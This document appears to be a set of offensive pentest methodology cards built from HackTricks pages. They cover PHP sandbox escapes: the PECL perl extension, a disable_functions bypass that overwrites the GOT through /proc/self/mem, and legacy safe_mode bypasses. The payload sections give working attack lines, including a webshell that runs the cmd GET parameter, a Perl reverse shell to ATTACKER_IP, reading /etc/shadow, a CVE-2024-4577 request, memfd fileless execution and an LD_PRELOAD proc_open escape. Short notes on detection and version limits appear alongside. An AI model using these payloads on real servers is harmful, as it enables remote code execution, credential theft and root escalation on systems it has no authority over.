## Exploitation
- Instantiate new perl() then $perl->eval() to run Perl - Perl code needs no /usr/bin/perl or PHP process-launch functions since interpreter is in-process
- Command exec: $perl->eval("system('id')")
- Perl ignores open_basedir -> read arbitrary files: $perl->eval('open(F,"/etc/shadow")...print while <F>')
- Reverse shell via IO::Socket::INET even if /usr/bin/perl blocked
- Inline::C compiles native helpers without ffi/pcntl; DBI enumerates MySQL data sources even without mysqli


## Escalation
- Full RCE as the PHP worker identity (OS perms/MAC/egress still apply)
- Exfiltrate read files via IO::Socket::INET / Net::HTTP without PHP descriptors
- setuid(0) via Inline::C only escalates if worker already privileged or separate LPE exists


## Bypasses
- Bypasses safe_mode, disable_functions, AND open_basedir (Perl runs outside PHP policy)
- CVE-2024-4577 PHP-CGI arg injection (Windows best-fit locale soft-hyphen->hyphen) injects -d extension= to load perl DLL even with dl() disabled and php.ini read-only; fixed 8.1.29/8.2.20/8.3.8, bypass CVE-2024-8926 fixed 8.1.30/8.2.24/8.3.12


## Payloads
```
$perl=new perl(); $perl->eval("system('".$_GET['cmd']."')");
IO::Socket::INET reverse shell: PeerHost=>ATTACKER_IP,PeerPort=>4444 ; open STDIN/STDOUT/STDERR '<&'/'>&' $c; exec('/bin/sh -i')
$perl->eval('open(F,"/etc/shadow")||die $!; print while <F>; close F;')
Inline C: char* escalate(){ setuid(0); system("/bin/bash -c 'id; cat /root/flag'"); }
CVE-2024-4577: POST /?%ADd+extension=C:\\xampp\\htdocs\\temp\\php_perl.dll+%ADd+auto_prepend_file%3dphp://input with <?php $p=new perl(); $p->eval("system('whoami')"); ?>
```


## Tools
- PECL perl-1.0.1 (unmaintained, PHP5-era ABI)
- phpize / build toolchain
- Inline::C
- DBI


## Notes
- safe_mode gone since PHP 5.4; technique mainly for legacy shared hosting / vuln labs
- extension directive is php.ini-only, cannot be set in .user.ini - attacker needs writable system INI or process-start primitive
- perl-1.0.1 PECL has no current drop-in Windows DLL, making the CVE-2024-4577 load prerequisite uncommon
- Extension must match PHP API/arch/thread-safety/Perl ABI


## Related
- disable_functions bypass
- open_basedir bypass
- legacy-php-safe-mode-bypasses
- CVE-2024-4577
- CVE-2024-8926

---

<!-- card:disable_functions-bypass-via-mem.md -->
### ▸ disable_functions Bypass via /proc/self/mem
*source: `methodology/cards/vuln/disable_functions-bypass-via-mem.md`*

# disable_functions Bypass via /proc/self/mem

`network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/disable_functions-bypass-via-mem.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/disable_functions-bypass-via-mem.md)

> A build-dependent x86-64 Linux technique that rewrites PHP's in-process open@plt GOT slot with the address of system via /proc/self/mem, so a later readfile() silently executes system() despite disable_functions.

## Fire when you see (fingerprints)
- PHP with restrictive disable_functions but code-exec available (webshell/eval)
- x86-64 Linux, kernel >= 2.6.39
- PHP-CGI or PHP-FPM SAPI (mod_php often lacks the required /proc access)
- Writable /proc/self/mem, readable /proc/self/maps
- open_basedir=Off or access to /lib and /proc paths
- Non-PIE / partial-RELRO ELF layout with resolvable GOT slot


## Detection
- php -r 'readfile("/proc/self/maps");' | grep libc  -> locate libc path/version
- objdump -R /usr/bin/php | grep '\sopen$'  -> find open R_X86_64_JUMP_SLOT offset
- readelf -s libc...so | egrep '\s(system|open)@@'  -> get system/open symbol offsets
- Check php_uname('a') for x86_64 and php_uname('r') for kernel >= 2.6.39


## Exploitation
- Parse /proc/self/exe ELF to find open@plt GOT offset
- Read current open address from /proc/self/mem, subtract open symbol offset to compute libc base
- Compute system address = libc_base + system_offset
- Open /proc/self/mem writable, fseek to open@plt offset, fwrite packed system address
- Call readfile('/usr/bin/id') which now dispatches to system('/usr/bin/id')


## Escalation
- Modern variant: engine-memory bug (legacy Serializable recursion UAF) -> arbitrary process-memory read -> recover resident native system() handler and call directly even when PHP name removed
- Self-resolving ROP: leak code pointer, walk to ELF base, parse in-memory image, forge HashTable/array-destruction metadata as control-transfer -> ROP -> mark buffer executable -> PIC launcher (defeats ASLR / varying builds)
- Fileless handoff: memfd_create('php-helper',0) -> dup2(fd,197) -> write helper ELF -> execveat(197,'',argv,NULL,AT_EMPTY_PATH); fd 197 persists across execve
- Root follow-on: keep helper in memfd, use Copy Fail (CVE-2026-31431) to overwrite page-cached /usr/bin/su so running su executes attacker code as root


## Bypasses
- Bypasses disable_functions by calling native system handler without the PHP-visible function name
- Bypasses open_basedir when required paths are reachable


## Payloads
```
$open_php = parseelf('/proc/self/exe', true); // open@plt offset
$mem=fopen('/proc/self/mem','wb'); fseek($mem,$open_php); fwrite($mem, packlli($system_addr));
readfile('/usr/bin/id'); // now runs system('/usr/bin/id')
memfd_create('php-helper',0); dup2(fd,197); execveat(197,'',argv,NULL,AT_EMPTY_PATH)
```


## Tools
- beched/php_disable_functions_bypass
- objdump, readelf
- Frida/manual memory parsing (modern variant)


## Notes
- Highly build-dependent; modern kernels, PIE/full RELRO, containers, SELinux/AppArmor, or different SAPI break it
- README '2.98' kernel note is a typo for 2.6.39
- Original by Beched (RDot.Org); modern full-chain from Calif wp2root write-up
- Detection/hunt signals: web/PHP workers opening /proc/self/mem, memfd_create, dup2 pinning high FD 197, execveat AT_EMPTY_PATH, setuid binary exec from web worker


## Related
- PHP Deserialization + Autoload Classes
- ROP & JOP
- Copy Fail AF_ALG splice page-cache overwrite CVE-2026-31431

---

<!-- card:legacy-php-safe-mode-bypasses.md -->
### ▸ Legacy PHP safe_mode Bypasses (Windows backslash, fopen srpath, proc_open LD_PRELOAD)
*source: `methodology/cards/vuln/legacy-php-safe-mode-bypasses.md`*

# Legacy PHP safe_mode Bypasses (Windows backslash, fopen srpath, proc_open LD_PRELOAD)

`network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/legacy-php-safe-mode-bypasses.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/legacy-php-safe-mode-bypasses.md)

> Three historical PHP safe_mode restriction bypasses (removed in PHP 5.4): a Windows leading-backslash command-path trick giving OS command execution, a srpath:// fopen write-outside-location trick, and a Linux proc_open LD_PRELOAD environment-injection path to run commands outside safe_mode.

## Fire when you see (fingerprints)
- ini_get('safe_mode') enabled (PHP <= 5.3; removed in 5.4.0)
- PHP_VERSION 5.2.9 or earlier on Windows for the backslash primitive
- empty safe_mode_exec_dir
- exec()/system()/passthru() still callable (not in disable_functions)
- proc_open() enabled with a writable directory (LD_PRELOAD variant)
- PHP 5.2.0 build for the srpath:// fopen bypass


## Detection
- Preflight: var_dump(PHP_OS, PHP_VERSION, ini_get('safe_mode'), ini_get('safe_mode_exec_dir'), ini_get('disable_functions'))
- Verify backslash primitive with a loopback ping: exec('\ping -n 1 127.0.0.1', $out, $rc)
- PHP 5.2.10+ returns 'Invalid absolute path.' for the leading-backslash form
- Empty result on old build is NOT proof of patch: check disable_functions, safe_mode_exec_dir, PATH, service-account process-creation permissions


## Exploitation
- Windows: prefix command with '\' so php_exec() separator pointer is string start; with empty exec dir the launcher receives '\command' and runs it under the web-server identity
- File-backed web PoC writes a cmd.bat ('cmd>abysssec.txt 2>&1'), runs exec('\start cmd.bat'), reads redirected output from disk
- fopen srpath:// traversal writes a file outside the intended location (shared hosting, attacker can already run PHP)
- Linux proc_open: set env ['LD_PRELOAD'=>path.'/a.so'] (5th arg = child env); loader preloads lib while launching /bin/sh -c; a hooked getuid() runs the command from .comm before the shell finishes, output moved to .comm1


## Escalation
- Backslash primitive => arbitrary OS command execution as web-server account
- proc_open LD_PRELOAD => command execution outside safe_mode restrictions


## Bypasses
- Leading '\' confuses safe_mode command-path construction (PHP bug #45997, fixed 5.2.10)
- LD_PRELOAD via proc_open's custom-environment argument escapes safe_mode
- srpath:// scheme bypasses fopen path restriction


## Payloads
```
exec('\ping -n 1 127.0.0.1', $out, $rc)
exec('\start cmd.bat')
php -r 'fopen("srpath://../../../../../../../dir/pliczek", "a");'
$environment = ["LD_PRELOAD" => $path."/a.so"]; proc_open("id > /tmp/a", $spec, $pipes, ".", $environment);
```


## Tools
- exec()/system()/passthru()
- proc_open()
- fopen()
- a custom LD_PRELOAD .so hooking getuid()


## Notes
- NOT a generic disable_functions bypass; all affected PHP releases are obsolete, safe_mode removed in 5.4.0
- Shared code path means only exec/system/passthru are confirmed for the backslash flaw; do not extend to every process API
- Reference-only / legacy lab material; the backslash PoC executes the cmd request param as an OS command


## Related
- php-useful-functions-disable_functions-open_basedir-bypass
- PHP bug #45997
- CVE-less legacy

---

